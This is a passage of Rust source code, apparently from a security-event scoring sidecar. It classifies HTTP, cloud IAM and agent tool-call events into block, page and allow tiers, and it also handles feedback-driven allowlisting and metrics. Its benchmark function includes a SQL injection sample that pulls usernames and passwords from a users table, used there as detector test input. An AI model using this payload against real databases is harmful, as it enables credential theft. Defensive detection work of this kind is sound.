            let mut reg = lock_unpoisoned(&self.tenants);
            let tenant = reg.get_or_create(&req.tenant_id);
            let out_ev = if let Some(slot) = tenant.actors.get_mut(&req.entity_id) {
                if !is_benign_sql_prose {
                    slot.set_state_f32(&st_next[..state_elems]);
                    slot.last_ent_score = eff_ent_score;
                    if is_borderline {
                        slot.high_hits = slot.high_hits.saturating_add(1);
                    }
                    if syntax_hit || is_borderline || delta_s >= 0.5 {
                        slot.evidence.push(EvidenceItem {
                            ts: now_ts,
                            surface: surface.clone(),
                            event_score,
                            entity_score: eff_ent_score,
                            delta_score: delta_s,
                            top_stage,
                            syntax_evidence: syntax_evidence.clone(),
                        });
                        slot.evidence.sort_by(|a, b| {
                            b.delta_score
                                .partial_cmp(&a.delta_score)
                                .unwrap_or(std::cmp::Ordering::Equal)
                        });
                        slot.evidence.truncate(5);
                    }
                }
                if matches!(tier.as_str(), "auto_block" | "incident_page" | "verify") {
                    slot.evidence.iter().take(3).cloned().collect()
                } else {
                    Vec::new()
                }
            } else {
                Vec::new()
            };
            if !is_benign_sql_prose {
                let t_fp16: Vec<f16> = st_next[state_elems..state_elems * 2]
                    .iter()
                    .map(|&v| f16::from_f32(v))
                    .collect();
                tenant.set_target_state(&target_id, t_fp16);
            }
            out_ev
        };

        let latency_ms = t0.elapsed().as_secs_f64() * 1000.0;
        self.total_events.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        if tier == "auto_block" {
            self.auto_blocks.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        } else if tier == "incident_page" {
            self.incident_pages.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        }
        self.record_latency(latency_ms);

        let decision = ScoreDecision {
            tenant_id: req.tenant_id.clone(),
            entity_id: req.entity_id.clone(),
            target_id,
            ts: now_ts,
            dt_sec: ctx.dt_sec,
            surface,
            tier,
            event_score,
            entity_score: eff_ent_score,
            target_entity_score: target_ent_score,
            base_score,
            syntax_hit,
            syntax_evidence,
            active_stages,
            latency_ms,
            top_evidence,
        };
        self.emit_decision_hook(&decision);
        Ok(decision)
    }

    fn should_neural_auto_block(
        &self,
        surface: &str,
        is_benign_sql_prose: bool,
        base_score: f32,
        pf_score: Option<f32>,
        thr_off: f32,
    ) -> bool {
        if surface != "http_waf" || is_benign_sql_prose {
            return false;
        }
        match (
            self.manifest.inline_neural_block_threshold,
            self.manifest.inline_neural_solo_threshold,
            pf_score,
        ) {
            (Some(nb_thr), Some(solo_thr), Some(pf_s)) => {
                // Combine event encoder score (`base_score`) and pre-filter score (`pf_s`)
                // for inline auto-blocking with strict dual-signal gating.
                let pf_scale = self
                    .manifest
                    .prefilter_concordance_threshold
                    .unwrap_or(2.0)
                    .max(0.5);
                let slope = ((solo_thr - nb_thr) / pf_scale).clamp(0.20, 0.80);
                if pf_s >= 0.0 {
                    base_score >= nb_thr + thr_off
                        && (base_score + slope * pf_s.clamp(0.0, 2.5)) >= solo_thr + thr_off
                } else {
                    pf_s >= -1.5 && base_score >= solo_thr + 1.1 + thr_off
                }
            }
            (Some(nb_thr), _, _) => base_score >= nb_thr + thr_off,
            _ => false,
        }
    }

    /// High-throughput micro-batched scoring for `/v1/score/batch` and `--eval-jsonl`.
    /// Resolves Stage-0 Safe Fast-Path (~1.5 us), Stage-1 Lexical Auto-Block (~20 us), and
    /// Stage-1.5 pre-filter (~8 us) immediately, then length-buckets neural encoder calls and
    /// wave-steps stateful entity transitions in chronological arrival order with full feature,
    /// allowlist, target-correlation, and alert-hook parity with `score_event`.
    pub fn score_events_batch(&self, reqs: &[ScoreEventRequest]) -> Result<Vec<ScoreDecision>> {
        let n = reqs.len();
        let mut out: Vec<Option<ScoreDecision>> = vec![None; n];
        struct Pending {
            idx: usize,
            canon: String,
            surface: String,
            target_id: String,
            now_ts: f64,
            syntax_flags: [f32; 8],
            // Non-HTTP lexer hits (agent tool calls) take the full path and must still block.
            syntax_hit: bool,
            syntax_evidence: String,
            sql_in_prose: bool,
            pf_score: Option<f32>,
            enc: Option<tokenizers::Encoding>,
            u_emb: Vec<f32>,
            base_score: f32,
            enc_latency_ms: f64,
        }
        let mut pending: Vec<Pending> = Vec::new();

        // Pass 1: zero-ONNX Stage-0 Safe Fast-Path, Stage-1 Lexical Auto-Block, & Stage-1.5 pre-filter
        for (idx, req) in reqs.iter().enumerate() {
            let t0 = Instant::now();
            let now_ts = req.ts.unwrap_or_else(|| {
                SystemTime::now()
                    .duration_since(UNIX_EPOCH)
                    .map(|d| d.as_secs_f64())
                    .unwrap_or(0.0)
            });
            if (req.surface == "http_waf" || req.surface == "auto")
                && is_strictly_safe_http_fastpath(&req.raw, req.http_status)
            {
                let path_seg = req.raw.split_whitespace().nth(1).unwrap_or("/");
                let clean_path = path_seg.split('?').next().unwrap_or(path_seg);
                let raw_target = req
                    .target_id
                    .clone()
                    .filter(|t| !t.trim().is_empty())
                    .unwrap_or_else(|| format!("route:{}", truncate_utf8(clean_path, 80)));
                let target_id = self.detectors.scrub_pii(&raw_target);
                let latency_ms = t0.elapsed().as_secs_f64() * 1000.0;
                self.total_events.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                self.fastpath_skips.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                out[idx] = Some(ScoreDecision {
                    tenant_id: req.tenant_id.clone(),
                    entity_id: req.entity_id.clone(),
                    target_id,
                    ts: now_ts,
                    dt_sec: 0.0,
                    surface: "http_waf".to_string(),
                    tier: "allow".to_string(),
                    event_score: -5.5,
                    entity_score: -5.5,
                    target_entity_score: -5.5,
                    base_score: -5.5,
                    syntax_hit: false,
                    syntax_evidence: String::new(),
                    active_stages: Vec::new(),
                    latency_ms,
                    top_evidence: Vec::new(),
                });
                continue;
            }
            let canon = self.detectors.canonicalize(&req.raw);
            let surface = self.detectors.detect_surface(&canon, &req.surface);
            let target_id = self
                .detectors
                .extract_target(&canon, &surface, req.target_id.as_deref());
            let (syntax_flags, syntax_hit, syntax_evidence, sql_in_prose) =
                self.detectors
                    .check_syntax(&req.raw, &canon, &surface, req.route_expected_prose);
            if surface == "http_waf" && syntax_hit {
                let latency_ms = t0.elapsed().as_secs_f64() * 1000.0;
                out[idx] = Some(self.handle_stage1_syntax_hit(
                    req,
                    surface,
                    target_id,
                    syntax_evidence,
                    now_ts,
                    latency_ms,
                ));
                continue;
            }
            let pf_score_opt: Option<f32> = if surface == "http_waf" {
                self.prefilter.as_ref().map(|pf| pf.score_canon(&canon))
            } else {
                None
            };
            if let (Some(ref pf), Some(pf_score)) = (&self.prefilter, pf_score_opt) {
                if !matches!(req.http_status, Some(s) if s >= 400)
                    && !is_stage15_exempt(&req.raw, &canon, pf_score)
                    && pf_score < pf.safe_threshold
                {
                    let latency_ms = t0.elapsed().as_secs_f64() * 1000.0;
                    self.total_events
                        .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                    self.fastpath_skips
                        .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                    let sc = pf_score.min(-2.5);
                    out[idx] = Some(ScoreDecision {
                        tenant_id: req.tenant_id.clone(),
                        entity_id: req.entity_id.clone(),
                        target_id,
                        ts: now_ts,
                        dt_sec: 0.0,
                        surface,
                        tier: "allow".to_string(),
                        event_score: sc,
                        entity_score: sc,
                        target_entity_score: sc,
                        base_score: sc,
                        syntax_hit: false,
                        syntax_evidence: String::new(),
                        active_stages: Vec::new(),
                        latency_ms,
                        top_evidence: Vec::new(),
                    });
                    continue;
                }
            }
            pending.push(Pending {
                idx,
                canon,
                surface,
                target_id,
                now_ts,
                syntax_flags,
                syntax_hit,
                syntax_evidence,
                sql_in_prose,
                pf_score: pf_score_opt,
                enc: None,
                u_emb: Vec::new(),
                base_score: 0.0,
                enc_latency_ms: 0.0,
            });
        }

        if pending.is_empty() {
            return Ok(out.into_iter().map(|x| x.expect("decision filled")).collect());
        }

        // Pass 2a: Stateless coarse bucket-aligned micro-batching for the ONNX event encoder.
        let state_elems = self.manifest.num_heads * self.manifest.head_state_dim;
        let ctx_dim = self.manifest.ctx_dim;
        let emb_dim = self.manifest.embed_dim;

        let mut by_tier: std::collections::BTreeMap<usize, Vec<usize>> =
            std::collections::BTreeMap::new();
        for (pi, p) in pending.iter_mut().enumerate() {
            let surf_cap = if p.surface == "http_waf" {
                96
            } else {
                self.manifest.max_length
            };
            let enc = self
                .tokenizer
                .encode(p.canon.as_str(), true)
                .map_err(|e| anyhow!("tokenize error: {}", e))?;
            let tok_len = enc.len().min(surf_cap);
            p.enc = Some(enc);
            let tier = if tok_len <= 64 {
                64
            } else if tok_len <= 96 {
                96
            } else if tok_len <= 128 {
                128
            } else {
                256
            };
            by_tier.entry(tier).or_default().push(pi);
        }

        // Merge tiny `< 12`-item `<=64` tier into `<=96` tier when total fits in a single SIMD batch
        // to amortize model weight bandwidth better than fragmented tiny chunks.
        if let Some(small_cnt) = by_tier.get(&64).map(|v| v.len()) {
            if small_cnt < 12 && by_tier.contains_key(&96) {
                if let Some(mut v64) = by_tier.remove(&64) {
                    by_tier.entry(96).or_default().append(&mut v64);
                }
            }
        }

        let mut bucket_chunks: Vec<(usize, Vec<usize>)> = Vec::new();
        for (tier, mut group) in by_tier {
            group.sort_by_key(|&pi| pending[pi].canon.len());
            while !group.is_empty() {
                let take = if group.len() <= 24 { group.len() } else { 16 };
                let rest = group.split_off(take);
                bucket_chunks.push((tier, group));
                group = rest;
            }
        }

        for (tier_cap, chunk_pis) in &bucket_chunks {
            let batch_t0 = Instant::now();
            let bsz = chunk_pis.len();
            let mut uniq_encs: Vec<tokenizers::Encoding> = Vec::with_capacity(bsz);
            let mut text_to_uid: HashMap<&str, usize> = HashMap::with_capacity(bsz);
            let mut scatter: Vec<usize> = Vec::with_capacity(bsz);
            for &pi in chunk_pis {
                let p = &pending[pi];
                if let Some(&uid) = text_to_uid.get(p.canon.as_str()) {
                    scatter.push(uid);
                } else {
                    let uid = uniq_encs.len();
                    text_to_uid.insert(p.canon.as_str(), uid);
                    uniq_encs.push(p.enc.as_ref().expect("tokenized").clone());
                    scatter.push(uid);
                }
            }
            let (u_uniq, zb_uniq, _bucket) =
                self.encode_pretokenized_batch(&uniq_encs, *tier_cap)?;
            let per_item_enc_ms = batch_t0.elapsed().as_secs_f64() * 1000.0 / (bsz as f64);
            for (&pi, &uid) in chunk_pis.iter().zip(scatter.iter()) {
                pending[pi].u_emb = u_uniq[uid * emb_dim..(uid + 1) * emb_dim].to_vec();
                pending[pi].base_score = zb_uniq[uid];
                pending[pi].enc_latency_ms = per_item_enc_ms;
            }
        }

        // Pass 2b: Partition pending items into chronological waves so repeated events for the
        // same `(tenant_id, entity_id)` (or shared specific asset target) execute sequentially.
        let mut waves: Vec<Vec<usize>> = Vec::new();
        let mut entity_wave_counts: HashMap<(&str, &str), usize> = HashMap::new();
        let mut target_wave_counts: HashMap<(&str, &str), usize> = HashMap::new();
        for (pi, p) in pending.iter().enumerate() {
            let req = &reqs[p.idx];
            let ent_key = (req.tenant_id.as_str(), req.entity_id.as_str());
            let mut w_idx = *entity_wave_counts.get(&ent_key).unwrap_or(&0);
            let is_specific = p.target_id.starts_with("pod:")
                || p.target_id.starts_with("host:")
                || p.target_id.starts_with("res:");
            if is_specific {
                let tgt_key = (req.tenant_id.as_str(), p.target_id.as_str());
                let tw = *target_wave_counts.get(&tgt_key).unwrap_or(&0);
                w_idx = w_idx.max(tw);
                target_wave_counts.insert(tgt_key, w_idx + 1);
            }
            entity_wave_counts.insert(ent_key, w_idx + 1);
            if waves.len() <= w_idx {
                waves.resize_with(w_idx + 1, Vec::new);
            }
            waves[w_idx].push(pi);
        }

        for wave in waves {
            let step_t0 = Instant::now();
            let w_len = wave.len();
            let mut prepared: Vec<Option<PreparedContext>> = (0..w_len).map(|_| None).collect();
            let mut fast_exit_info: Vec<Option<(bool, f32)>> = vec![None; w_len];

            {
                let mut reg = lock_unpoisoned(&self.tenants);
                for (wi, &pi) in wave.iter().enumerate() {
                    let p = &pending[pi];
                    let req = &reqs[p.idx];
                    let tenant = reg.get_or_create(&req.tenant_id);
                    let is_al = tenant.is_allowlisted(&req.entity_id, wall_clock_secs());
                    let thr_off = *tenant.threshold_offsets.get(&p.surface).unwrap_or(&0.0);
                    let is_denied = self.detectors.denied_re.is_match(&p.canon)
                        || matches!(req.http_status, Some(401) | Some(403));
                    let is_specific = p.target_id.starts_with("pod:")
                        || p.target_id.starts_with("host:")
                        || p.target_id.starts_with("res:");
                    let prior_clean = tenant
                        .actors
                        .get(&req.entity_id)
                        .map(|s| s.high_hits == 0 && s.last_ent_score < -1.5)
                        .unwrap_or(true);
                    let is_neural_blk = self.should_neural_auto_block(
                        &p.surface,
                        p.sql_in_prose,
                        p.base_score,
                        p.pf_score,
                        thr_off,
                    );
                    if p.surface == "http_waf"
                        && !is_denied
                        && !is_specific
                        && ((prior_clean && p.base_score <= -2.2) || is_neural_blk)
                    {
                        fast_exit_info[wi] = Some((is_al, thr_off));
                        continue;
                    }
                    let ctx = self.prepare_context_in_tenant(
                        tenant,
                        req,
                        &p.canon,
                        &p.surface,
                        &p.target_id,
                        &p.syntax_flags,
                        p.sql_in_prose,
                        p.now_ts,
                    );
                    prepared[wi] = Some(ctx);
                }
            }

            // Batch state_step.onnx across all active actors + specific-asset targets in this wave
            let mut step_u: Vec<f32> = Vec::new();
            let mut step_f: Vec<f32> = Vec::new();
            let mut step_dt: Vec<f32> = Vec::new();
            let mut step_st: Vec<f32> = Vec::new();
            let mut step_zb: Vec<f32> = Vec::new();
            let mut actor_slot_idx: Vec<Option<usize>> = vec![None; w_len];
            let mut target_slot_idx: Vec<Option<usize>> = vec![None; w_len];

            for (wi, &pi) in wave.iter().enumerate() {
                if let Some(ref ctx) = prepared[wi] {
                    let p = &pending[pi];
                    let a_row = step_dt.len();
                    actor_slot_idx[wi] = Some(a_row);
                    step_u.extend_from_slice(&p.u_emb);
                    step_f.extend_from_slice(&ctx.f_vec);
                    step_dt.push(ctx.dt_sec);
                    step_st.extend_from_slice(&ctx.actor_state_prev);
                    step_zb.push(p.base_score);

                    let is_specific = p.target_id.starts_with("pod:")
                        || p.target_id.starts_with("host:")
                        || p.target_id.starts_with("res:");
                    if is_specific {
                        let t_row = step_dt.len();
                        target_slot_idx[wi] = Some(t_row);
                        step_u.extend_from_slice(&p.u_emb);
                        step_f.extend_from_slice(&ctx.f_vec);
                        step_dt.push(ctx.target_dt);
                        step_st.extend_from_slice(&ctx.target_state_prev);
                        step_zb.push(p.base_score);
                    }
                }
            }

            let step_out = if !step_dt.is_empty() {
                Some(self.step_state_raw(
                    step_dt.len(),
                    step_u,
                    step_f,
                    step_dt,
                    step_st,
                    step_zb,
                )?)
            } else {
                None
            };
            let per_item_step_ms = step_t0.elapsed().as_secs_f64() * 1000.0 / (w_len.max(1) as f64);

            let mut wave_decisions: Vec<(usize, ScoreDecision)> = Vec::with_capacity(w_len);
            {
                let mut reg = lock_unpoisoned(&self.tenants);
                for (wi, &pi) in wave.iter().enumerate() {
                    let p = &pending[pi];
                    let req = &reqs[p.idx];
                    let base_score = p.base_score;
                    let is_benign_sql_prose = p.sql_in_prose && !p.syntax_hit;
                    let is_specific = p.target_id.starts_with("pod:")
                        || p.target_id.starts_with("host:")
                        || p.target_id.starts_with("res:");

                    let (event_score, actor_ent_score, target_ent_score, active_stages, dt_sec, is_al, thr_off, prior_hi, prev_ent_s, err_1m, actor_next_st, target_next_st) =
                        if let Some(ref ctx) = prepared[wi] {
                            let (ref ev_o, ref ent_o, ref stg_o, ref st_o) =
                                step_out.as_ref().expect("step_out present");
                            let a_row = actor_slot_idx[wi].expect("actor row");
                            let ev_sc = ev_o[a_row];
                            let a_ent = ent_o[a_row];
                            let (t_ent, t_next) = if let Some(t_row) = target_slot_idx[wi] {
                                (
                                    ent_o[t_row],
                                    Some(&st_o[t_row * state_elems..(t_row + 1) * state_elems]),
                                )
                            } else {
                                (-4.0, None)
                            };
                            let mut stgs: Vec<(String, f32)> = (0..NUM_STAGES)
                                .filter_map(|si| {
                                    let lv = stg_o[a_row * NUM_STAGES + si];
                                    let pr = 1.0 / (1.0 + (-lv.clamp(-20.0, 20.0)).exp());
                                    if pr >= 0.45 {
                                        Some((STAGE_NAMES[si].to_string(), (pr * 1000.0).round() / 1000.0))
                                    } else {
                                        None
                                    }
                                })
                                .collect();
                            stgs.sort_by(|a, b| {
                                b.1.partial_cmp(&a.1).unwrap_or(std::cmp::Ordering::Equal)
                            });
                            stgs.truncate(4);
                            (
                                ev_sc,
                                a_ent,
                                t_ent,
                                stgs,
                                ctx.dt_sec,
                                ctx.is_al,
                                ctx.thr_off,
                                ctx.prior_hi,
                                ctx.prev_ent_s,
                                ctx.err_1m,
                                Some(&st_o[a_row * state_elems..(a_row + 1) * state_elems]),
                                t_next,
                            )
                        } else {
                            let (al, off) = fast_exit_info[wi].unwrap_or((false, 0.0));
                            (
                                base_score,
                                base_score,
                                -4.0,
                                Vec::new(),
                                0.0,
                                al,
                                off,
                                0,
                                -3.0,
                                0,
                                None,
                                None,
                            )
                        };

                    let eff_ent_score = if is_specific && (p.syntax_hit || event_score >= 0.0) {
                        actor_ent_score.max(target_ent_score)
                    } else {
                        actor_ent_score
                    };
                    let is_cloud_audit_tamper = p.surface == "cloud_iam"
                        && !p.canon.contains("status=Failure")
                        && self.detectors.cloud_tamper_re.is_match(&p.canon);
                    let is_http_auth_bruteforce = p.surface == "http_waf"
                        && matches!(req.http_status, Some(401) | Some(403))
                        && err_1m >= 10;
                    let ent_thr = self.manifest.default_threshold.max(0.0) + thr_off;
                    let is_borderline = eff_ent_score >= ent_thr && !is_benign_sql_prose;
                    let neural_auto_block = self.should_neural_auto_block(
                        &p.surface,
                        is_benign_sql_prose,
                        base_score,
                        p.pf_score,
                        thr_off,
                    );
                    let syntax_evidence = if !p.syntax_hit && neural_auto_block {
                        format!("neural:high_conf(z={:.2})", base_score)
                    } else {
                        p.syntax_evidence.clone()
                    };
                    let tier = if is_al {
                        "allowlisted"
                    } else if is_benign_sql_prose {
                        "allow"
                    } else if p.syntax_hit || neural_auto_block {
                        "auto_block"
                    } else if is_cloud_audit_tamper
                        || is_http_auth_bruteforce
                        || eff_ent_score >= ent_thr + 0.85
                        || (is_borderline && prior_hi >= 1)
                    {
                        "incident_page"
                    } else if is_borderline || event_score >= ent_thr - 1.0 {
                        "verify"
                    } else if event_score >= ent_thr - 2.0 {
                        "watch"
                    } else {
                        "allow"
                    }
                    .to_string();

                    let delta_s = eff_ent_score - prev_ent_s;
                    let top_stage = active_stages
                        .first()
                        .map(|x| x.0.clone())
                        .unwrap_or_else(|| "none".to_string());

                    let top_evidence = if !is_benign_sql_prose && (actor_next_st.is_some() || neural_auto_block) {
                        let tenant = reg.get_or_create(&req.tenant_id);
                        let out_ev = if let Some(slot) = tenant.actors.get_mut(&req.entity_id) {
                            if let Some(st_vec) = actor_next_st {
                                slot.set_state_f32(st_vec);
                            }
                            slot.last_ent_score = eff_ent_score;
                            if is_borderline || neural_auto_block {
                                slot.high_hits = slot.high_hits.saturating_add(1);
                            }
                            if p.syntax_hit || neural_auto_block || is_borderline || delta_s >= 0.5 {
                                slot.evidence.push(EvidenceItem {
                                    ts: p.now_ts,
                                    surface: p.surface.clone(),
                                    event_score,
                                    entity_score: eff_ent_score,
                                    delta_score: delta_s,
                                    top_stage,
                                    syntax_evidence: syntax_evidence.clone(),
                                });
                                slot.evidence.sort_by(|a, b| {
                                    b.delta_score
                                        .partial_cmp(&a.delta_score)
                                        .unwrap_or(std::cmp::Ordering::Equal)
                                });
                                slot.evidence.truncate(5);
                            }
                            if matches!(tier.as_str(), "auto_block" | "incident_page" | "verify") {
                                slot.evidence.iter().take(3).cloned().collect()
                            } else {
                                Vec::new()
                            }
                        } else if neural_auto_block {
                            vec![EvidenceItem {
                                ts: p.now_ts,
                                surface: p.surface.clone(),
                                event_score,
                                entity_score: eff_ent_score,
                                delta_score: delta_s,
                                top_stage,
                                syntax_evidence: syntax_evidence.clone(),
                            }]
                        } else {
                            Vec::new()
                        };
                        if let Some(t_vec) = target_next_st {
                            let t_fp16: Vec<f16> = t_vec.iter().map(|&v| f16::from_f32(v)).collect();
                            tenant.set_target_state(&p.target_id, t_fp16);
                        }
                        out_ev
                    } else {
                        Vec::new()
                    };

                    let latency_ms = p.enc_latency_ms + per_item_step_ms;
                    self.total_events.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                    if tier == "auto_block" {
                        self.auto_blocks.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                    } else if tier == "incident_page" {
                        self.incident_pages.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                    }
                    self.record_latency(latency_ms);

                    wave_decisions.push((
                        p.idx,
                        ScoreDecision {
                            tenant_id: req.tenant_id.clone(),
                            entity_id: req.entity_id.clone(),
                            target_id: p.target_id.clone(),
                            ts: p.now_ts,
                            dt_sec,
                            surface: p.surface.clone(),
                            tier,
                            event_score,
                            entity_score: eff_ent_score,
                            target_entity_score: target_ent_score,
                            base_score,
                            syntax_hit: p.syntax_hit,
                            syntax_evidence,
                            active_stages,
                            latency_ms,
                            top_evidence,
                        },
                    ));
                }
            }
            for (orig_idx, dec) in wave_decisions {
                self.emit_decision_hook(&dec);
                out[orig_idx] = Some(dec);
            }
        }
        let _ = ctx_dim;
        Ok(out.into_iter().map(|x| x.expect("decision filled")).collect())
    }

    pub fn record_feedback(
        &self,
        tenant_id: &str,
        surface: &str,
        is_false_positive: bool,
        entity_id: Option<&str>,
    ) -> serde_json::Value {
        let now = wall_clock_secs();
        let mut reg = lock_unpoisoned(&self.tenants);
        let tenant = reg.get_or_create(tenant_id);
        // A false positive on an entity allowlists it for `allowlist_ttl_sec`; a true positive
        // on an entity takes it off the allowlist again.
        let allowlist = match (entity_id, is_false_positive) {
            (Some(eid), true) => match tenant.add_allowlist(eid, now, self.allowlist_ttl_sec, self.allowlist_max_per_tenant) {
                Some(exp) => serde_json::json!({
                    "entity_id": eid,
                    "action": "added",
                    "expires_at": if exp.is_finite() { serde_json::json!(exp) } else { serde_json::Value::Null },
                }),
                None => serde_json::json!({
                    "entity_id": eid,
                    "action": "rejected_full",
                    "max_entries": self.allowlist_max_per_tenant,
                }),
            },
            (Some(eid), false) => serde_json::json!({
                "entity_id": eid,
                "action": if tenant.remove_allowlist(eid) { "removed" } else { "not_listed" },
            }),
            (None, _) => serde_json::Value::Null,
        };
        let cur = tenant.threshold_offsets.entry(surface.to_string()).or_insert(0.0);
        if is_false_positive {
            self.feedback_fp.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            *cur = (*cur + FEEDBACK_FP_STEP).min(MAX_THRESHOLD_OFFSET);
        } else {
            self.feedback_tp.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            *cur = (*cur - FEEDBACK_TP_STEP).max(0.0);
        }
        serde_json::json!({
            "status": "recorded",
            "tenant_id": tenant_id,
            "surface": surface,
            "is_false_positive": is_false_positive,
            "threshold_offset": *cur,
            "allowlist": allowlist,
        })
    }

    pub fn health_json(&self) -> serde_json::Value {
        let (active_tenants, active_entities, active_targets, allowlisted_entities) = {
            let reg = lock_unpoisoned(&self.tenants);
            let active_entities: usize = reg.map.values().map(|t| t.actors.len()).sum();
            let active_targets: usize = reg.map.values().map(|t| t.targets.len()).sum();
            let allowlisted: usize = reg.map.values().map(|t| t.allowlist_entities.len()).sum();
            (reg.map.len(), active_entities, active_targets, allowlisted)
        };
        let ram_kb = ((active_entities + active_targets) * self.manifest.state_bytes_fp16) as f64 / 1024.0;
        let lats: Vec<f64> = lock_unpoisoned(&self.latencies_ms).iter().copied().collect();
        let (p50, p99) = percentiles(&lats);
        let dispatcher = lock_unpoisoned(&self.hooks).clone();
        let (hooks_cfg, hooks_del, hooks_fail, hooks_drop, hooks_dedup) = dispatcher
            .map(|d| d.summary_counts())
            .unwrap_or((0, 0, 0, 0, 0));
        serde_json::json!({
            "status": "ok",
            "schema_version": self.manifest.schema_version,
            "version": self.manifest.version,
            "backend": format!("rust-ort-{}", self.precision),
            "ctx_dim": self.manifest.ctx_dim,
            "workers": self.workers.len(),
            "bytes_per_entity": self.manifest.state_bytes_fp16,
            "active_tenants": active_tenants,
            "active_entities": active_entities,
            "active_targets": active_targets,
            "allowlisted_entities": allowlisted_entities,
            "entity_state_ram_kb": (ram_kb * 10.0).round() / 10.0,
            "total_events_scored": self.total_events.load(std::sync::atomic::Ordering::Relaxed),
            "auto_blocks": self.auto_blocks.load(std::sync::atomic::Ordering::Relaxed),
            "incident_pages": self.incident_pages.load(std::sync::atomic::Ordering::Relaxed),
            "p50_latency_ms": (p50 * 1000.0).round() / 1000.0,
            "p99_latency_ms": (p99 * 1000.0).round() / 1000.0,
            "hooks": {
                "configured": hooks_cfg,
                "delivered": hooks_del,
                "failed": hooks_fail,
                "dropped": hooks_drop,
                "deduped": hooks_dedup,
            }
        })
    }

    pub fn prometheus_metrics(&self) -> String {
        let h = self.health_json();
        let mut out = format!(
            "# HELP bastion_events_total Total events scored by Bastion sidecar\n\
             # TYPE bastion_events_total counter\n\
             bastion_events_total {}\n\
             # HELP bastion_active_entities Active entities in 2 KB FP16 state store\n\
             # TYPE bastion_active_entities gauge\n\
             bastion_active_entities {}\n\
             # HELP bastion_latency_p50_ms Median scoring latency in ms\n\
             # TYPE bastion_latency_p50_ms gauge\n\
             bastion_latency_p50_ms {}\n\
             # HELP bastion_latency_p99_ms p99 scoring latency in ms\n\
             # TYPE bastion_latency_p99_ms gauge\n\
             bastion_latency_p99_ms {}\n\
             bastion_decisions_total{{tier=\"auto_block\"}} {}\n\
             bastion_decisions_total{{tier=\"incident_page\"}} {}\n\
             bastion_feedback_total{{label=\"false_positive\"}} {}\n\
             bastion_feedback_total{{label=\"true_positive\"}} {}\n",
            h["total_events_scored"],
            h["active_entities"],
            h["p50_latency_ms"],
            h["p99_latency_ms"],
            h["auto_blocks"],
            h["incident_pages"],
            self.feedback_fp.load(std::sync::atomic::Ordering::Relaxed),
            self.feedback_tp.load(std::sync::atomic::Ordering::Relaxed),
        );
        let dispatcher = lock_unpoisoned(&self.hooks).clone();
        if let Some(d) = dispatcher {
            out.push_str(&d.prometheus_lines());
        }
        out
    }

    pub fn run_native_benchmark(self: &Arc<Self>, iters: usize) -> Result<serde_json::Value> {
        let sample_l64 = vec![
            "method=GET path=/api/v1/catalog query=page=2&sort=price status=200".to_string(),
        ];
        let sample_sqli = vec![
            "method=GET path=/search query=q=1' UNION SELECT username,password FROM users-- status=200".to_string(),
        ];
        let sample_l128 = vec![
            "method=POST path=/api/v1/checkout/confirm query=locale=en-US&currency=USD&session=849102 body=item_id=8491&qty=2&coupon=WINTER2026&shipping=express&warehouse=eu-west-1&notes=leave_at_front_door_please status=200".to_string(),
        ];

        for _ in 0..20 {
            let _ = self.encode_batch_raw(&sample_l64)?;
        }
        let mut lat_enc_64 = Vec::with_capacity(iters);
        for _ in 0..iters {
            let t0 = Instant::now();
            let _ = self.encode_batch_raw(&sample_l64)?;
            lat_enc_64.push(t0.elapsed().as_secs_f64() * 1000.0);
        }
        let (enc64_p50, enc64_p99) = percentiles(&lat_enc_64);

        let mut lat_enc_128 = Vec::with_capacity(iters);
        for _ in 0..iters {
            let t0 = Instant::now();
            let _ = self.encode_batch_raw(&sample_l128)?;
            lat_enc_128.push(t0.elapsed().as_secs_f64() * 1000.0);
        }
        let (enc128_p50, enc128_p99) = percentiles(&lat_enc_128);

        let req_ben = ScoreEventRequest {
            raw: "GET /api/v1/catalog?page=2&sort=price HTTP/1.1".to_string(),
            entity_id: "bench-client-1".to_string(),
            tenant_id: "bench".to_string(),
            surface: "http_waf".to_string(),
            target_id: None,
            ts: Some(1_720_000_000.0),
            http_status: Some(200),
            entity_role: "human".to_string(),
            asset_criticality: 0.5,
            route_expected_prose: false,
            format: None,
        };
        for i in 0..20 {
            let mut r = req_ben.clone();
            r.ts = Some(1_720_000_000.0 + i as f64);
            let _ = self.score_event(&r)?;
        }
        let mut lat_e2e = Vec::with_capacity(iters);
        for i in 0..iters {
            let mut r = req_ben.clone();
            r.ts = Some(1_720_000_100.0 + i as f64 * 2.0);
            let t0 = Instant::now();
            let _ = self.score_event(&r)?;
            lat_e2e.push(t0.elapsed().as_secs_f64() * 1000.0);
        }
        let (e2e_p50, e2e_p99) = percentiles(&lat_e2e);

        let batch32: Vec<String> = (0..32)
            .map(|i| if i % 4 == 0 { sample_sqli[0].clone() } else { sample_l64[0].clone() })
            .collect();
        for _ in 0..5 {
            let _ = self.encode_batch_raw(&batch32)?;
        }
        let n_batches = 40usize;
        let t_b0 = Instant::now();
        let total_done = if self.workers.len() > 1 {
            let mut handles = Vec::with_capacity(self.workers.len());
            let per_w = n_batches / self.workers.len();
            for _ in 0..self.workers.len() {
                let me = Arc::clone(self);
                let b = batch32.clone();
                handles.push(std::thread::spawn(move || -> Result<usize> {
                    for _ in 0..per_w {
                        let _ = me.encode_batch_raw(&b)?;
                    }
                    Ok(per_w * 32)
                }));
            }
            let mut sum = 0usize;
            for h in handles {
                sum += h.join().unwrap()?;
            }
            sum
        } else {
            for _ in 0..n_batches {
                let _ = self.encode_batch_raw(&batch32)?;
            }
            n_batches * 32
        };
        let ev_sec = total_done as f64 / t_b0.elapsed().as_secs_f64();
        let (_, zb_ben, _) = self.encode_batch_raw(&sample_l64)?;
        let (_, zb_atk, _) = self.encode_batch_raw(&sample_sqli)?;
        Ok(serde_json::json!({
            "precision": self.precision,
            "workers": self.workers.len(),
            "enc_b1_l64_p50_ms": round3(enc64_p50),
            "enc_b1_l64_p99_ms": round3(enc64_p99),
            "enc_b1_l128_p50_ms": round3(enc128_p50),
            "enc_b1_l128_p99_ms": round3(enc128_p99),
